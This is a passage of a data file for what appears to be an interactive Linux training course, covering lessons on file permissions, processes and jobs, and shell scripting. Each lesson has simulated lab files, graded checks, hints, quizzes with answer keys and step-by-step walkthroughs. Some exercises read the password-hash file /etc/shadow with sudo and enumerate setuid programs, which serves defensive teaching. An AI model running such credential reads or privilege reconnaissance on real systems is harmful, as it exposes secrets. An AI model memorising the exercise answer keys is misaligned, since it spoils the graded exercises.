</ul>
`,module:"02-linux-101"},{schema_version:1,id:"09-permissions",title:"Users and permissions",summary:"Decide who may read, change and run. Fix five real mistakes, and use root without fear.",track:"core",difficulty:"intermediate",estimated_minutes:30,tags:["linux","permissions","sudo","setuid"],objectives:["Read and set permissions in letters and numbers","Use sudo well","Find dangerous permissions"],standards:{mitre_attack:["T1222.002","T1548.001","T1548.003"],cwe:["CWE-732"]},lesson:"lesson.md",desktop:{machine:"linux",apps:["terminal","perms","files","guide"],open:["terminal"],files:[{path:"/home/learner/report.sh",mode:"644",content:`#!/bin/bash
echo "Disk use on $(hostname):"
df -h | grep /srv
`},{path:"/home/learner/keys/id_backup",mode:"644",content:`-----BEGIN OPENSSH PRIVATE KEY-----
this-is-a-simulated-key-and-opens-nothing
-----END OPENSSH PRIVATE KEY-----
`},{path:"/srv/share/payments.csv",owner:"priya",group:"analysts",mode:"666",content:`date,to,amount
2026-11-02,crane parts,1200
`},{path:"/srv/www/intranet/upload",dir:!0,owner:"root",group:"root",mode:"755"}]},checks:[{id:"id",title:"Which group, shared with priya and marcus, are you in?",detail:"`id` or `groups`, then look in `/etc/group`.",type:"answer_submitted",prompt:"Group",accept:["analysts"],titleHtml:"Which group, shared with priya and marcus, are you in?",detailHtml:"<code>id</code> or <code>groups</code>, then look in <code>/etc/group</code>."},{id:"calc",title:"In the Permission Calculator, set: owner reads and writes, group reads, others nothing",type:"simulated_state",condition:"perm.mode == 640",titleHtml:"In the Permission Calculator, set: owner reads and writes, group reads, others nothing"},{id:"x",title:"Make `report.sh` executable for you, and run it",detail:"Start it as `./report.sh`.",type:"simulated_state",condition:"typed(/^(\\.\\/|~\\/|\\/home\\/learner\\/)report\\.sh/)",titleHtml:"Make <code>report.sh</code> executable for you, and run it",detailHtml:"Start it as <code>./report.sh</code>."},{id:"key",title:"`keys/id_backup` is a private key that everyone can read. Make it yours alone",detail:"Only the owner may read and write.",type:"simulated_state",condition:"perm(/home/learner/keys/id_backup, rw-------)",titleHtml:"<code>keys/id_backup</code> is a private key that everyone can read. Make it yours alone",detailHtml:"Only the owner may read and write."},{id:"ww",title:"Find the file under `/srv` that anyone can change",detail:"`find /srv -type f -perm -o+w`",type:"answer_submitted",prompt:"File name",accept:["payments.csv","/srv/share/payments.csv"],titleHtml:"Find the file under <code>/srv</code> that anyone can change",detailHtml:"<code>find /srv -type f -perm -o+w</code>"},{id:"fix",title:"Take away write access for others on that file",detail:"It belongs to priya, so you need `sudo`. The password is shellschool.",type:"simulated_state",condition:"perm(/srv/share/payments.csv, rw-rw-r--) || perm(/srv/share/payments.csv, rw-rw----) || perm(/srv/share/payments.csv, rw-r-----) || perm(/srv/share/payments.csv, rw-r--r--)",titleHtml:"Take away write access for others on that file",detailHtml:"It belongs to priya, so you need <code>sudo</code>. The password is shellschool."},{id:"own",title:"The web server cannot write to `/srv/www/intranet/upload`. Give the folder to user and group `www-data`",type:"simulated_state",condition:"owner(/srv/www/intranet/upload, www-data:www-data)",titleHtml:"The web server cannot write to <code>/srv/www/intranet/upload</code>. Give the folder to user and group <code>www-data</code>"},{id:"shadow",title:"Try to read `/etc/shadow` as yourself, then with `sudo`",type:"simulated_state",condition:"tried(/^cat \\/etc\\/shadow/) && typed(/^sudo .*\\/etc\\/shadow/)",titleHtml:"Try to read <code>/etc/shadow</code> as yourself, then with <code>sudo</code>"},{id:"suid",title:"How many setuid programs does this computer have?",detail:"They run as their owner, which is root. `-perm -4000`",type:"answer_submitted",prompt:"Programs",accept:["3","three"],titleHtml:"How many setuid programs does this computer have?",detailHtml:"They run as their owner, which is root. <code>-perm -4000</code>"},{id:"umask",title:"Set your umask so that new files are private, then create `diary.txt`",type:"simulated_state",condition:"perm(/home/learner/diary.txt, rw-------) && ran(umask)",titleHtml:"Set your umask so that new files are private, then create <code>diary.txt</code>"},{id:"root",title:"Become root, look at who you are, then go back to being yourself",detail:"`sudo -i`, `whoami`, `exit`",type:"simulated_state",condition:"became && left",titleHtml:"Become root, look at who you are, then go back to being yourself",detailHtml:"<code>sudo -i</code>, <code>whoami</code>, <code>exit</code>"}],flags:[],hints:[{unlocks_after_seconds:50,cost_points:5,text:"`chmod +x report.sh` adds execute. `chmod 600 keys/id_backup` leaves only the owner.",html:"<code>chmod +x report.sh</code> adds execute. <code>chmod 600 keys/id_backup</code> leaves only the owner."},{unlocks_after_seconds:110,cost_points:5,text:"`sudo chmod o-w /srv/share/payments.csv` and `sudo chown www-data:www-data /srv/www/intranet/upload`.",html:"<code>sudo chmod o-w /srv/share/payments.csv</code> and <code>sudo chown www-data:www-data /srv/www/intranet/upload</code>."},{unlocks_after_seconds:180,cost_points:10,text:"`umask 077`, then `touch diary.txt`. If the file already exists, remove it first, because umask only affects new files.",html:"<code>umask 077</code>, then <code>touch diary.txt</code>. If the file already exists, remove it first, because umask only affects new files."}],quiz:[{id:"q1",prompt:"What does `chmod 750 script.sh` allow?",options:["Group can change it","Owner everything, group read and run, others nothing","Owner read only","Everyone can run it"],correct:1,explanation:"7 is 4+2+1, 5 is 4+1 and 0 is nothing.",promptHtml:"What does <code>chmod 750 script.sh</code> allow?",optionsHtml:["Group can change it","Owner everything, group read and run, others nothing","Owner read only","Everyone can run it"],explHtml:"7 is 4+2+1, 5 is 4+1 and 0 is nothing."},{id:"q2",prompt:"Why is `chmod 777` nearly always the wrong fix?",options:["It is slow","It lets every user and every hacked service change the file","It removes the owner","It does not work on folders"],correct:1,explanation:"Find out who needs access and give it to that user or group only.",promptHtml:"Why is <code>chmod 777</code> nearly always the wrong fix?",optionsHtml:["It is slow","It lets every user and every hacked service change the file","It removes the owner","It does not work on folders"],explHtml:"Find out who needs access and give it to that user or group only."},{id:"q3",prompt:"On a folder what does execute mean?",options:["You may enter it and reach what is inside","Nothing","The folder can be run","You may delete it"],correct:0,explanation:"Read lets you list the names. Execute lets you go in.",promptHtml:"On a folder what does execute mean?",optionsHtml:["You may enter it and reach what is inside","Nothing","The folder can be run","You may delete it"],explHtml:"Read lets you list the names. Execute lets you go in."},{id:"q4",prompt:"Why do attackers look for setuid programs?",options:["They hold passwords","A flaw in one can give them root","They are hidden","They are fast"],correct:1,explanation:"The program runs with its owner's rights no matter who starts it.",promptHtml:"Why do attackers look for setuid programs?",optionsHtml:["They hold passwords","A flaw in one can give them root","They are hidden","They are fast"],explHtml:"The program runs with its owner&#39;s rights no matter who starts it."}],walk:`<ol>
<li><code>id</code>: you are in analysts. <code>grep analysts /etc/group</code></li>
<li>Open the Permission Calculator and set 640.</li>
<li><code>chmod +x report.sh</code>, then <code>./report.sh</code></li>
<li><code>chmod 600 keys/id_backup</code></li>
<li><code>find /srv -type f -perm -o+w</code>: payments.csv</li>
<li><code>sudo chmod o-w /srv/share/payments.csv</code></li>
<li><code>sudo chown www-data:www-data /srv/www/intranet/upload</code></li>
<li><code>cat /etc/shadow</code>, then <code>sudo cat /etc/shadow</code></li>
<li><code>find / -type f -perm -4000 2&gt;/dev/null | wc -l</code>: 3</li>
<li><code>umask 077</code>, then <code>touch diary.txt</code></li>
<li><code>sudo -i</code>, <code>whoami</code>, <code>exit</code></li>
</ol>
`,lessonHtml:`<h2>What you&#39;ll learn</h2>
<ul>
<li>How Linux decides who may do what</li>
<li>How to say it in letters and in numbers</li>
<li>Which mistakes attackers hope for</li>
</ul>
<h2>Users and groups</h2>
<p>Every user has a number (<strong>UID</strong>) and belongs to one or more <strong>groups</strong>. Root is number 0 and may do everything.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>File</th>
<th>Holds</th>
</tr>
</thead>
<tbody><tr>
<td><code>/etc/passwd</code></td>
<td>Users, home folders, shells. Anyone can read it. No passwords inside</td>
</tr>
<tr>
<td><code>/etc/shadow</code></td>
<td>Password hashes. Only root</td>
</tr>
<tr>
<td><code>/etc/group</code></td>
<td>Groups and their members</td>
</tr>
</tbody></table></div>
<p><code>whoami</code>, <code>id</code> and <code>groups</code> tell you about yourself. <code>who</code>, <code>w</code> and <code>last</code> tell you who else is, or was, here.</p>
<h2>Reading <code>rwxr-x---</code></h2>
<p>Three blocks of three: <strong>owner</strong>, <strong>group</strong>, <strong>everyone else</strong>.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Letter</th>
<th>Number</th>
<th>On a file</th>
<th>On a folder</th>
</tr>
</thead>
<tbody><tr>
<td><code>r</code></td>
<td>4</td>
<td>Read it</td>
<td>List the names</td>
</tr>
<tr>
<td><code>w</code></td>
<td>2</td>
<td>Change it</td>
<td>Add and delete files</td>
</tr>
<tr>
<td><code>x</code></td>
<td>1</td>
<td>Run it</td>
<td>Enter it</td>
</tr>
</tbody></table></div>
<p>Add the numbers in each block: <code>rwx</code> 7, <code>rw-</code> 6, <code>r-x</code> 5, <code>r--</code> 4.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Mode</th>
<th>Typical use</th>
</tr>
</thead>
<tbody><tr>
<td><code>644</code></td>
<td>Normal files</td>
</tr>
<tr>
<td><code>755</code></td>
<td>Programs and folders</td>
</tr>
<tr>
<td><code>600</code></td>
<td>Private keys, secrets</td>
</tr>
<tr>
<td><code>700</code></td>
<td>Private folders</td>
</tr>
<tr>
<td><code>640</code></td>
<td>Logs that one group may read</td>
</tr>
</tbody></table></div>
<h2>Changing</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>chmod 640 f</code></td>
<td>Set the mode with numbers</td>
</tr>
<tr>
<td><code>chmod u+x,o-r f</code></td>
<td>Change it with letters: <code>u</code> owner, <code>g</code> group, <code>o</code> others, <code>a</code> all</td>
</tr>
<tr>
<td><code>chown priya:analysts f</code></td>
<td>Change owner and group. Needs root. <code>-R</code> for a whole folder</td>
</tr>
<tr>
<td><code>chgrp analysts f</code></td>
<td>Change only the group</td>
</tr>
<tr>
<td><code>umask 077</code></td>
<td>Which rights to leave out on new files</td>
</tr>
<tr>
<td><code>passwd</code></td>
<td>Change a password</td>
</tr>
</tbody></table></div>
<h2>Special bits</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Bit</th>
<th>Looks like</th>
<th>Effect</th>
</tr>
</thead>
<tbody><tr>
<td>setuid, 4000</td>
<td><code>rws------</code></td>
<td>Runs as the file&#39;s owner. <code>passwd</code> needs it to change <code>/etc/shadow</code></td>
</tr>
<tr>
<td>setgid, 2000</td>
<td><code>rwxrws---</code></td>
<td>On a folder: new files keep the folder&#39;s group</td>
</tr>
<tr>
<td>sticky, 1000</td>
<td><code>rwxrwxrwt</code></td>
<td>On <code>/tmp</code>: you may delete only your own files</td>
</tr>
</tbody></table></div>
<h2>Root, with care</h2>
<ul>
<li><code>sudo command</code> runs one command as root, and writes it to the log. Prefer this.</li>
<li><code>sudo -l</code> shows what you may do.</li>
<li><code>sudo -i</code> and <code>su -</code> open a root shell. Leave with <code>exit</code> when you are done.</li>
</ul>
<p><strong>Least privilege</strong> means giving each person and program exactly what they need. It is the cheapest protection there is.</p>
<h2>Further reading</h2>
<ul>
<li><a href="https://cwe.mitre.org/data/definitions/732.html" target="_blank" rel="noopener noreferrer">CWE-732: Incorrect Permission Assignment</a></li>
<li><a href="https://attack.mitre.org/techniques/T1548/001/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK T1548.001: Setuid and Setgid</a></li>
</ul>
`,module:"02-linux-101"},{schema_version:1,id:"10-processes-and-jobs",title:"Processes, jobs and system health",summary:"See what is running and how full the machine is, stop what should not be, and keep long jobs alive after you leave.",track:"core",difficulty:"intermediate",estimated_minutes:30,tags:["linux","processes","signals","jobs"],objectives:["Read ps and top","Stop processes with the right signal","Run jobs in the background","Check disk and memory"],standards:{mitre_attack:["T1057","T1496"]},lesson:"lesson.md",desktop:{machine:"linux",apps:["terminal","taskmgr","guide"],open:["terminal"],procs:[{pid:3301,user:"marcus",name:"reindex",cmd:"/opt/tools/reindex --all --forever",cpu:96.4,mem:6.1,rss:244120,vsz:512e3,stat:"R",time:"211:07",start:"Nov17",stubborn:!0},{pid:3410,user:"learner",name:"oldsync",cmd:"/home/learner/bin/oldsync --depot north",start:"Nov12",rss:5100},{pid:3411,user:"learner",name:"oldsync",cmd:"/home/learner/bin/oldsync --depot south",start:"Nov12",rss:5100},{pid:3412,user:"learner",name:"oldsync",cmd:"/home/learner/bin/oldsync --depot east",start:"Nov12",rss:5100}]},checks:[{id:"ps",title:"What is the process ID of the nginx master process?",detail:"`ps aux | grep nginx`",type:"answer_submitted",prompt:"PID",accept:["934"],titleHtml:"What is the process ID of the nginx master process?",detailHtml:"<code>ps aux | grep nginx</code>"},{id:"tree",title:"Draw the tree of processes",detail:"`pstree`",type:"simulated_state",condition:"ran(pstree) || typed(/^ps .*(f|--forest)/)",titleHtml:"Draw the tree of processes",detailHtml:"<code>pstree</code>"},{id:"top",title:"Something is using almost a whole CPU core. What is it called?",detail:"Open `top`. Leave with `q`.",type:"answer_submitted",prompt:"Process name",accept:["reindex","/opt/tools/reindex"],titleHtml:"Something is using almost a whole CPU core. What is it called?",detailHtml:"Open <code>top</code>. Leave with <code>q</code>."},{id:"who",title:"Which user started it?",type:"answer_submitted",prompt:"User",accept:["marcus"],titleHtml:"Which user started it?"},{id:"kill9",title:"Stop it. A polite request will not be enough",detail:"It belongs to somebody else, so use `sudo`. Try `kill` first, then `kill -9`.",type:"simulated_state",condition:"noproc(reindex)",titleHtml:"Stop it. A polite request will not be enough",detailHtml:"It belongs to somebody else, so use <code>sudo</code>. Try <code>kill</code> first, then <code>kill -9</code>."},{id:"pkill",title:"Three copies of `oldsync` are left over from last week. Stop all of them with one command",detail:"`pkill` or `killall` works by name.",type:"simulated_state",condition:"noproc(oldsync) && typed(/^(pkill|killall) /)",titleHtml:"Three copies of <code>oldsync</code> are left over from last week. Stop all of them with one command",detailHtml:"<code>pkill</code> or <code>killall</code> works by name."},{id:"bg",title:"Start `sleep 300` in the background, then list your jobs",detail:"`&` at the end, then `jobs`.",type:"simulated_state",condition:"job-bg && ran(jobs)",titleHtml:"Start <code>sleep 300</code> in the background, then list your jobs",detailHtml:"<code>&amp;</code> at the end, then <code>jobs</code>."},{id:"stop",title:"Start `sleep 200` normally, pause it with Ctrl+Z, and let it continue in the background",detail:"`bg` continues the last paused job.",type:"simulated_state",condition:"ctrlz && ran(bg)",titleHtml:"Start <code>sleep 200</code> normally, pause it with Ctrl+Z, and let it continue in the background",detailHtml:"<code>bg</code> continues the last paused job."},{id:"fg",title:"Bring a job back with `fg` and end it with Ctrl+C",type:"simulated_state",condition:"tried(/^fg/) && ctrlc",titleHtml:"Bring a job back with <code>fg</code> and end it with Ctrl+C"},{id:"nohup",title:"Start `sleep 500` so that it survives when you log out",detail:"`nohup command &`",type:"simulated_state",condition:"typed(/^nohup .*&\\s*$/)",titleHtml:"Start <code>sleep 500</code> so that it survives when you log out",detailHtml:"<code>nohup command &amp;</code>"},{id:"nice",title:"Run something with a lower priority",detail:"`nice -n 10 command`",type:"simulated_state",condition:"ran(nice) || ran(renice)",titleHtml:"Run something with a lower priority",detailHtml:"<code>nice -n 10 command</code>"},{id:"df",title:"How full is the main disk, the one mounted on `/`?",detail:"`df -h` lists every file system.",type:"answer_submitted",prompt:"Percent used",accept:["78","78%"],titleHtml:"How full is the main disk, the one mounted on <code>/</code>?",detailHtml:"<code>df -h</code> lists every file system."},{id:"du",title:"Find out which folder in `/var` is the largest, and how much memory is free",detail:"`du -sh /var/* | sort -h`, then `free -h`.",type:"simulated_state",condition:"typed(/^(sudo )?du /) && ran(free)",titleHtml:"Find out which folder in <code>/var</code> is the largest, and how much memory is free",detailHtml:"<code>du -sh /var/* | sort -h</code>, then <code>free -h</code>."}],flags:[],hints:[{unlocks_after_seconds:40,cost_points:5,text:"In `top`, the busiest process is at the top. `ps aux --sort=-%cpu | head` shows the same list once.",html:"In <code>top</code>, the busiest process is at the top. <code>ps aux --sort=-%cpu | head</code> shows the same list once."},{unlocks_after_seconds:100,cost_points:5,text:"`sudo kill -9 3301`. The signal 9 cannot be ignored. `pkill oldsync` stops all three.",html:"<code>sudo kill -9 3301</code>. The signal 9 cannot be ignored. <code>pkill oldsync</code> stops all three."},{unlocks_after_seconds:170,cost_points:10,text:"Type `sleep 200`, press Ctrl+Z, type `bg`. Then `fg` and Ctrl+C. Then `nohup sleep 500 &` and `nice -n 10 ls`.",html:"Type <code>sleep 200</code>, press Ctrl+Z, type <code>bg</code>. Then <code>fg</code> and Ctrl+C. Then <code>nohup sleep 500 &amp;</code> and <code>nice -n 10 ls</code>."}],quiz:[{id:"q1",prompt:"Why try `kill` before `kill -9`?",options:["There is no difference","Signal 15 lets the program save and clean up. Signal 9 does not","Signal 9 needs root","It is shorter"],correct:1,explanation:"Signal 9 is handled by the kernel. The program never gets a chance to react.",promptHtml:"Why try <code>kill</code> before <code>kill -9</code>?",optionsHtml:["There is no difference","Signal 15 lets the program save and clean up. Signal 9 does not","Signal 9 needs root","It is shorter"],explHtml:"Signal 9 is handled by the kernel. The program never gets a chance to react."},{id:"q2",prompt:"What does a load average of 4.0 mean on a computer with 4 cores?",options:["On average all cores are busy and nothing is waiting","It is broken","Four users are logged in","It is 4% busy"],correct:0,explanation:"Compare the load with the number of cores. More than that means things are waiting.",promptHtml:"What does a load average of 4.0 mean on a computer with 4 cores?",optionsHtml:["On average all cores are busy and nothing is waiting","It is broken","Four users are logged in","It is 4% busy"],explHtml:"Compare the load with the number of cores. More than that means things are waiting."},{id:"q3",prompt:"You close an SSH window while a long copy is running. What happens without nohup?",options:["It restarts","It continues","It pauses","It gets a hangup signal and usually stops"],correct:3,explanation:"`nohup`, `tmux` and services exist for this.",promptHtml:"You close an SSH window while a long copy is running. What happens without nohup?",optionsHtml:["It restarts","It continues","It pauses","It gets a hangup signal and usually stops"],explHtml:"<code>nohup</code>, <code>tmux</code> and services exist for this."}],walk:`<ol>
<li><code>ps aux | grep nginx</code>: the master is 934.</li>
<li><code>pstree</code></li>
<li><code>top</code>: reindex, by marcus, near 96%. <code>q</code></li>
<li><code>sudo kill 3301</code>. Still there. <code>sudo kill -9 3301</code></li>
<li><code>pkill oldsync</code></li>
<li><code>sleep 300 &amp;</code>, then <code>jobs</code></li>
<li><code>sleep 200</code>, Ctrl+Z, <code>bg</code></li>
<li><code>fg</code>, Ctrl+C</li>
<li><code>nohup sleep 500 &amp;</code></li>
<li><code>nice -n 10 ls</code></li>
<li><code>df -h</code>: 78% on <code>/</code></li>
<li><code>du -sh /var/* | sort -h</code>, then <code>free -h</code></li>
</ol>
`,lessonHtml:`<h2>What you&#39;ll learn</h2>
<ul>
<li>How to read a process list</li>
<li>How to stop something the right way</li>
<li>How to run several things from one terminal</li>
</ul>
<h2>Looking</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Shows</th>
</tr>
</thead>
<tbody><tr>
<td><code>ps aux</code></td>
<td>Every process, once</td>
</tr>
<tr>
<td><code>ps -ef</code></td>
<td>The same with parent IDs</td>
</tr>
<tr>
<td><code>ps aux --sort=-%cpu</code></td>
<td>Busiest first</td>
</tr>
<tr>
<td><code>pstree</code></td>
<td>Who started what</td>
</tr>
<tr>
<td><code>top</code></td>
<td>A live view. <code>M</code> sorts by memory, <code>P</code> by CPU, <code>k</code> kills, <code>q</code> leaves</td>
</tr>
<tr>
<td><code>pgrep nginx</code></td>
<td>Only the process IDs</td>
</tr>
<tr>
<td><code>watch -n 2 cmd</code></td>
<td>Repeats a command every two seconds</td>
</tr>
<tr>
<td><code>uptime</code></td>
<td>Load average over 1, 5 and 15 minutes</td>
</tr>
</tbody></table></div>
<p>In <code>ps aux</code>, look at <strong>USER</strong>, <strong>PID</strong>, <strong>%CPU</strong>, <strong>%MEM</strong>, <strong>STAT</strong> and <strong>COMMAND</strong>. STAT <code>R</code> is running, <code>S</code> sleeping, <code>T</code> stopped, <code>Z</code> a zombie: finished, but its parent has not noticed.</p>
<h2>Signals</h2>
<p><code>kill</code> sends a <strong>signal</strong>. Despite the name, most are polite.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Signal</th>
<th>Name</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td>1</td>
<td>HUP</td>
<td>The terminal closed. Many services reload their settings</td>
</tr>
<tr>
<td>2</td>
<td>INT</td>
<td>Ctrl+C</td>
</tr>
<tr>
<td>9</td>
<td>KILL</td>
<td>Stop now. Cannot be ignored</td>
</tr>
<tr>
<td>15</td>
<td>TERM</td>
<td>Please finish. The default</td>
</tr>
<tr>
<td>18, 19</td>
<td>CONT, STOP</td>
<td>Continue, pause</td>
</tr>
</tbody></table></div>
<p><code>pkill name</code> and <code>killall name</code> work by name. Check with <code>pgrep -l name</code> first.</p>
<h2>Jobs</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Write</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>cmd &amp;</code></td>
<td>Start in the background</td>
</tr>
<tr>
<td><code>Ctrl+Z</code></td>
<td>Pause what is running</td>
</tr>
<tr>
<td><code>jobs</code></td>
<td>List your jobs</td>
</tr>
<tr>
<td><code>bg</code>, <code>fg</code></td>
<td>Continue in the background, or bring to the front</td>
</tr>
<tr>
<td><code>fg %2</code>, <code>kill %2</code></td>
<td>Pick a job by number</td>
</tr>
<tr>
<td><code>wait</code></td>
<td>Wait for all background jobs</td>
</tr>
<tr>
<td><code>nohup cmd &amp;</code></td>
<td>Keep going after you log out</td>
</tr>
</tbody></table></div>
<h2>Priority and time</h2>
<ul>
<li><code>nice -n 10 cmd</code> starts something with lower priority. <code>renice</code> changes it later. Only root may go below zero.</li>
<li><code>time cmd</code> tells you how long it took.</li>
<li><code>timeout 10 cmd</code> stops it after ten seconds.</li>
</ul>
<h2>Is the machine healthy?</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Answers</th>
</tr>
</thead>
<tbody><tr>
<td><code>df -h</code></td>
<td>How full is each disk?</td>
</tr>
<tr>
<td><code>du -sh folder</code></td>
<td>How big is this folder? <code>du -sh * | sort -h</code> finds the largest</td>
</tr>
<tr>
<td><code>free -h</code></td>
<td>How much memory is left? Look at the column <strong>available</strong></td>
</tr>
<tr>
<td><code>lsblk</code></td>
<td>Which disks and partitions exist?</td>
</tr>
<tr>
<td><code>lscpu</code></td>
<td>Which processor, and how many cores?</td>
</tr>
</tbody></table></div>
<p>A full disk breaks more servers than attackers do. Databases stop and logs go missing, often in the middle of the night.</p>
<h2>Further reading</h2>
<ul>
<li><a href="https://man7.org/linux/man-pages/man7/signal.7.html" target="_blank" rel="noopener noreferrer">Linux manual: signal(7)</a></li>
</ul>
`,module:"02-linux-101"},{schema_version:1,id:"11-shell-and-scripts",title:"Your shell and your first scripts",summary:"Shape the shell to fit you, then write three small programs that do real work.",track:"core",difficulty:"intermediate",estimated_minutes:35,tags:["linux","bash","scripting","environment"],objectives:["Use variables and the environment","Make settings permanent","Write scripts with arguments, tests and loops"],standards:{mitre_attack:["T1059.004","T1574.007","T1546.004"]},lesson:"lesson.md",desktop:{machine:"linux",apps:["terminal","editor","files","guide"],open:["terminal"],files:[{path:"/home/learner/servers.txt",content:`web01
files01
backup01
`},{path:"/home/learner/reports/monday.txt",content:`all quiet
`},{path:"/home/learner/reports/tuesday.txt",content:`berth 4 door open at night
`},{path:"/home/learner/reports/wednesday.txt",content:`all quiet
`}]},checks:[{id:"var",title:"Store your favourite port in a variable called `PORT` and print it",detail:"No spaces around `=`. Read it back with a dollar sign.",type:"simulated_state",condition:"typed(/^PORT=\\S+/) && typed(/echo .*\\$\\{?PORT/)",titleHtml:"Store your favourite port in a variable called <code>PORT</code> and print it",detailHtml:"No spaces around <code>=</code>. Read it back with a dollar sign."},{id:"env",title:"Which variable holds the list of folders the shell searches for programs?",detail:"`env` prints them all.",type:"answer_submitted",prompt:"Variable",accept:["PATH","$PATH"],titleHtml:"Which variable holds the list of folders the shell searches for programs?",detailHtml:"<code>env</code> prints them all."},{id:"exp",title:"Make `PORT` visible to programs you start",detail:"`export`",type:"simulated_state",condition:"typed(/^export PORT/)",titleHtml:"Make <code>PORT</code> visible to programs you start",detailHtml:"<code>export</code>"},{id:"code",title:"Run `ls /nope`, then print its exit code. What is it?",detail:"`$?` holds the exit code of the last command. 0 means it worked.",type:"answer_submitted",prompt:"Exit code",accept:["2"],titleHtml:"Run <code>ls /nope</code>, then print its exit code. What is it?",detailHtml:"<code>$?</code> holds the exit code of the last command. 0 means it worked."},{id:"al",title:"Make an alias `logs` that goes to `/var/log`, and make it permanent",detail:"Add the line to the end of `~/.bashrc`, then load it with `source`.",type:"simulated_state",condition:"has(/home/learner/.bashrc, /alias logs=/) && sourced",titleHtml:"Make an alias <code>logs</code> that goes to <code>/var/log</code>, and make it permanent",detailHtml:"Add the line to the end of <code>~/.bashrc</code>, then load it with <code>source</code>."},{id:"s1",title:"Write `hello.sh`. It should greet the name you give it, and you should be able to run it with `./hello.sh Mira`",detail:"First line `#!/bin/bash`. The first argument is `$1`. Do not forget `chmod +x`.",type:"simulated_state",condition:"has(/home/learner/hello.sh, /^#!\\/bin\\/(ba)?sh[\\s\\S]*\\$\\{?1/) && typed(/^\\.\\/hello\\.sh \\S+/)",titleHtml:"Write <code>hello.sh</code>. It should greet the name you give it, and you should be able to run it with <code>./hello.sh Mira</code>",detailHtml:"First line <code>#!/bin/bash</code>. The first argument is <code>$1</code>. Do not forget <code>chmod +x</code>."},{id:"s2",title:"Write `count.sh`. It should print how many reports in `reports` do not say `all quiet`",detail:"Use `$( )` and `grep -L` or a loop. Run it with `bash count.sh`.",type:"simulated_state",condition:"has(/home/learner/count.sh, /grep|for/) && typed(/^(bash |\\.\\/)count\\.sh/)",titleHtml:"Write <code>count.sh</code>. It should print how many reports in <code>reports</code> do not say <code>all quiet</code>",detailHtml:"Use <code>$( )</code> and <code>grep -L</code> or a loop. Run it with <code>bash count.sh</code>."},{id:"s3",title:"Write `check.sh`. It should ping every server in `servers.txt` once and print `up` or `down` for each",detail:"Read the file with a loop, then use `if ping -c 1 ...; then`.",type:"simulated_state",condition:"has(/home/learner/check.sh, /(for|while)[\\s\\S]*ping[\\s\\S]*(done)/) && has(/home/learner/check.sh, /if|&&/) && typed(/^(bash |\\.\\/)check\\.sh/)",titleHtml:"Write <code>check.sh</code>. It should ping every server in <code>servers.txt</code> once and print <code>up</code> or <code>down</code> for each",detailHtml:"Read the file with a loop, then use <code>if ping -c 1 ...; then</code>."},{id:"safe",title:"Run a script with `bash -x` to watch every step",detail:"This is the easiest way to find a bug.",type:"simulated_state",condition:"typed(/^bash -x /)",titleHtml:"Run a script with <code>bash -x</code> to watch every step",detailHtml:"This is the easiest way to find a bug."},{id:"path",title:"Move `hello.sh` to `~/bin`, add that folder to `PATH`, and run `hello.sh` from anywhere",detail:'`export PATH="$HOME/bin:$PATH"`',type:"simulated_state",condition:"exists(/home/learner/bin/hello.sh) && path-changed && typed(/^hello\\.sh/)",titleHtml:"Move <code>hello.sh</code> to <code>~/bin</code>, add that folder to <code>PATH</code>, and run <code>hello.sh</code> from anywhere",detailHtml:"<code>export PATH=&quot;$HOME/bin:$PATH&quot;</code>"}],flags:[],hints:[{unlocks_after_seconds:60,cost_points:5,text:"`echo \"alias logs='cd /var/log'\" >> ~/.bashrc`, then `source ~/.bashrc`. Two arrows, or you will erase the file.",html:"<code>echo &quot;alias logs=&#39;cd /var/log&#39;&quot; &gt;&gt; ~/.bashrc</code>, then <code>source ~/.bashrc</code>. Two arrows, or you will erase the file."},{unlocks_after_seconds:150,cost_points:5,text:'hello.sh has two lines: `#!/bin/bash` and `echo "Hello, $1"`. Write it with nano, vim or the Text Editor.',html:"hello.sh has two lines: <code>#!/bin/bash</code> and <code>echo &quot;Hello, $1&quot;</code>. Write it with nano, vim or the Text Editor."},{unlocks_after_seconds:260,cost_points:10,text:'check.sh: `for s in $(cat servers.txt); do if ping -c 1 $s > /dev/null; then echo "$s up"; else echo "$s down"; fi; done`. count.sh: `grep -L \'all quiet\' reports/*.txt | wc -l`.',html:"check.sh: <code>for s in $(cat servers.txt); do if ping -c 1 $s &gt; /dev/null; then echo &quot;$s up&quot;; else echo &quot;$s down&quot;; fi; done</code>. count.sh: <code>grep -L &#39;all quiet&#39; reports/*.txt | wc -l</code>."}],quiz:[{id:"q1",prompt:"What does `NAME = Mira` do in bash?",options:["Prints Mira","Compares two values","Sets the variable","Fails, because bash looks for a program called NAME"],correct:3,explanation:"No spaces around the equals sign.",promptHtml:"What does <code>NAME = Mira</code> do in bash?",optionsHtml:["Prints Mira","Compares two values","Sets the variable","Fails, because bash looks for a program called NAME"],explHtml:"No spaces around the equals sign."},{id:"q2",prompt:'Why write `"$file"` with quotes in a script?',options:["It looks better","Names with spaces stay in one piece","Quotes are required","It is faster"],correct:1,explanation:"Without quotes, `my file.txt` becomes two arguments.",promptHtml:"Why write <code>&quot;$file&quot;</code> with quotes in a script?",optionsHtml:["It looks better","Names with spaces stay in one piece","Quotes are required","It is faster"],explHtml:"Without quotes, <code>my file.txt</code> becomes two arguments."},{id:"q3",prompt:"An attacker can write to a folder that is first in your PATH. So what?",options:["Your password changes","Your PATH becomes longer","Nothing","They can put a fake `ls` there and you will run it"],correct:3,explanation:"The shell runs the first match it finds. That is also why the current folder is not in PATH.",promptHtml:"An attacker can write to a folder that is first in your PATH. So what?",optionsHtml:["Your password changes","Your PATH becomes longer","Nothing","They can put a fake <code>ls</code> there and you will run it"],explHtml:"The shell runs the first match it finds. That is also why the current folder is not in PATH."},{id:"q4",prompt:"What is `$?` right after a command that worked?",options:["0","1","empty","true"],correct:0,explanation:"Zero means success. Everything else is some kind of failure.",promptHtml:"What is <code>$?</code> right after a command that worked?",optionsHtml:["0","1","empty","true"],explHtml:"Zero means 